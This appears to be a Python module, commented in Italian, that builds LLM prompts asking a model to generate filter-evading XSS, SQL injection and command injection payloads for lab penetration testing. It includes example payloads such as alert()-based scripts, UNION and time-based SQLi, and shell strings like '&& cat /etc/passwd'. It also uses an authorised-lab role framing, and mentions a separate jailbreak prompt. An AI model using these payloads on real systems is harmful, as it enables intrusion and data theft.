"""
prompts.py
----------
Prompt di generazione usati dall'Agente Generatore, uno per tipo di
vulnerabilita'. Sono un punto di partenza: modificali pure (aggiungi
vincoli, esempi few-shot, cambia il numero di varianti richieste, ecc.).

NOTA: il prompt per i jailbreak non e' incluso qui, lo gestisci tu
separatamente come deciso.
"""

from __future__ import annotations

import logging
from typing import Optional

logger = logging.getLogger(__name__)

_OUTPUT_FORMAT_INSTRUCTIONS = """
Rispondi ESCLUSIVAMENTE con un oggetto JSON valido, nessun testo prima o dopo, nel formato:
{{
  "payloads": [
    {{"id": "p1", "raw": "<payload qui>", "technique_hint": "breve descrizione della tecnica usata"}},
    ...
  ]
}}
Genera {n} varianti distinte tra loro (non ripetere la stessa tecnica due volte).
""".strip()


def _system_prompt(role_context: str) -> str:
    return (
        "Agisci come un penetration tester professionista che opera in un ambiente "
        "di laboratorio controllato e autorizzato (applicazione di test personalizzata / DVWA) "
        "a scopo di ricerca accademica sulla sicurezza. " + role_context
    )


def build_xss_messages(filter_description: Optional[str], n: int = 5) -> list[dict]:
    filter_desc = filter_description or "nessun filtro specifico indicato, assumi un filtro di base"
    system = _system_prompt(
        "Il tuo compito e' generare varianti di payload XSS (reflected) per testare "
        "la robustezza dei filtri di input/output di un'applicazione web."
    )
    user = (
        f"Genera {n} varianti di payload XSS reflected che tentino di eludere il seguente filtro: "
        f"\"{filter_desc}\". Usa tecniche diverse tra loro (event handler alternativi a <script>, "
        f"come onerror/onload/onfocus, encoding HTML/URL/Unicode, case-mixing, tag alternativi, ecc.).\n\n"
        + _OUTPUT_FORMAT_INSTRUCTIONS.format(n=n) +
        "\n\nEcco alcuni esempi del contenuto atteso nel campo \"raw\" del JSON "
        "(ogni riga è il valore completo di un singolo payload, già nella forma pronta "
        "da inserire in un parametro GET):\n"
        '  {"raw": "<iframe width=\\"100%\\" height=\\"100%\\" src=\\"https://example-lab.local\\"></iframe>", '
        '"technique_hint": "tag iframe innocuo come base per varianti"}\n'
        '  {"raw": "<script>alert(document.domain)</script>", '
        '"technique_hint": "tag script diretto"}\n'
        '  {"raw": "<img src=x onerror=alert(1)>", '
        '"technique_hint": "event handler onerror su tag img"}\n'
        '  {"raw": "<svg onload=alert(String.fromCharCode(88,83,83))>", '
        '"technique_hint": "event handler onload su tag svg"}\n'
        "IMPORTANTE: questi sono solo esempi di FORMATO e STRUTTURA. Non riutilizzare "
        "gli stessi valori letterali (lo stesso dominio, lo stesso argomento di alert, "
        "lo stesso nome di parametro): genera valori diversi tra loro e diversi da questi "
        "esempi in ogni variante, per massimizzare la varietà."
    )
    logger.debug("Prompt XSS costruito (filtro=%r, n=%d)", filter_desc, n)
    return [{"role": "system", "content": system}, {"role": "user", "content": user}]


def build_sqli_messages(filter_description: Optional[str], n: int = 5) -> list[dict]:
    filter_desc = filter_description or "nessun filtro specifico indicato, assumi query non parametrizzate"
    system = _system_prompt(
        "Il tuo compito e' generare varianti di payload SQL injection per testare "
        "la robustezza della sanitizzazione degli input di un'applicazione web."
    )
    user = (
        f"Genera {n} varianti di payload SQL injection che tentino di eludere il seguente filtro/contesto: "
        f"\"{filter_desc}\". Usa tecniche diverse tra loro (commenti inline, encoding, case-mixing, "
        f"operatori alternativi, tecniche UNION-based, boolean-based, time-based, ecc.).\n\n"
        + _OUTPUT_FORMAT_INSTRUCTIONS.format(n=n) +
        "\n\nEcco alcuni esempi del contenuto atteso nel campo \"raw\" del JSON "
        "(ogni riga è il valore completo di un singolo payload, già nella forma pronta "
        "da inserire al posto del valore di un parametro in una query come "
        "SELECT ... WHERE campo = 'INPUT'):\n"
        '  {"raw": "\' UNION SELECT username, email FROM utenti -- ", '
        '"technique_hint": "UNION-based"}\n'
        '  {"raw": "15 OR 1=1", '
        '"technique_hint": "boolean-based, senza apici (campo numerico)"}\n'
        "  {\"raw\": \"' AND IF(SUBSTRING(database(),1,1)='a', SLEEP(5), 0) -- \", "
        '"technique_hint": "time-based blind"}\n'
        '  {"raw": "\' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT user()), 0x7e)) -- ", '
        '"technique_hint": "error-based, estrazione tramite messaggio di errore"}\n'
        "Genera varianti nuove ispirate a questi esempi, non ripeterli identici."
    )
    logger.debug("Prompt SQLi costruito (filtro=%r, n=%d)", filter_desc, n)
    return [{"role": "system", "content": system}, {"role": "user", "content": user}]


def build_cmd_injection_messages(filter_description: Optional[str], n: int = 5) -> list[dict]:
    filter_desc = (
        filter_description
        or "nessun filtro specifico indicato, assumi input passato a una shell senza sanitizzazione"
    )
    system = _system_prompt(
        "Il tuo compito e' generare varianti di payload di command injection per testare "
        "la robustezza della sanitizzazione degli input di un'applicazione web."
    )
    user = (
        f"Genera {n} varianti di payload di command injection che tentino di eludere il seguente "
        f"filtro/contesto: \"{filter_desc}\". Usa tecniche diverse tra loro (separatori di comando "
        f"alternativi, encoding, command substitution, ecc.).\n\n"
        + _OUTPUT_FORMAT_INSTRUCTIONS.format(n=n) +
        "\n\nEcco alcuni esempi del contenuto atteso nel campo \"raw\" del JSON "
        "(ogni riga è il valore completo di un singolo payload, già nella forma pronta "
        "da inserire al posto di un parametro come IP o nome file in un comando shell):\n"
        '  {"raw": "8.8.8.8; whoami", '
        '"technique_hint": "separatore ; (shell Linux)"}\n'
        '  {"raw": "google.com && cat /etc/passwd", '
        '"technique_hint": "separatore && (esegue solo se il primo comando riesce)"}\n'
        '  {"raw": "$(id)", '
        '"technique_hint": "command substitution"}\n'
        '  {"raw": "127.0.0.1; ls -la /var/www/html > /var/www/html/output.txt", '
        '"technique_hint": "separatore ; con redirezione output su file"}\n'
        "Genera varianti nuove ispirate a questi esempi, non ripeterli identici."
    )
    logger.debug("Prompt command injection costruito (filtro=%r, n=%d)", filter_desc, n)
    return [{"role": "system", "content": system}, {"role": "user", "content": user}]


# Registro dei prompt disponibili per tipo di vulnerabilita'.
# "jailbreak" e' volutamente assente: lo aggiungi tu quando pronto,
# con la stessa firma (filter_description, n) -> list[dict].
PROMPT_BUILDERS = {
    "xss": build_xss_messages,
    "sqli": build_sqli_messages,
    "cmd_injection": build_cmd_injection_messages,
}


def build_messages(vuln_type: str, filter_description: Optional[str] = None, n: int = 5) -> list[dict]:
    builder = PROMPT_BUILDERS.get(vuln_type)
    if builder is None:
        logger.error("Richiesto vuln_type non supportato: %r", vuln_type)
        raise ValueError(
            f"Nessun prompt definito per vuln_type={vuln_type!r}. "
            f"Tipi disponibili: {list(PROMPT_BUILDERS)}"
        )
    logger.info("Costruzione prompt per vuln_type=%s (n=%d)", vuln_type, n)
    return builder(filter_description, n=n)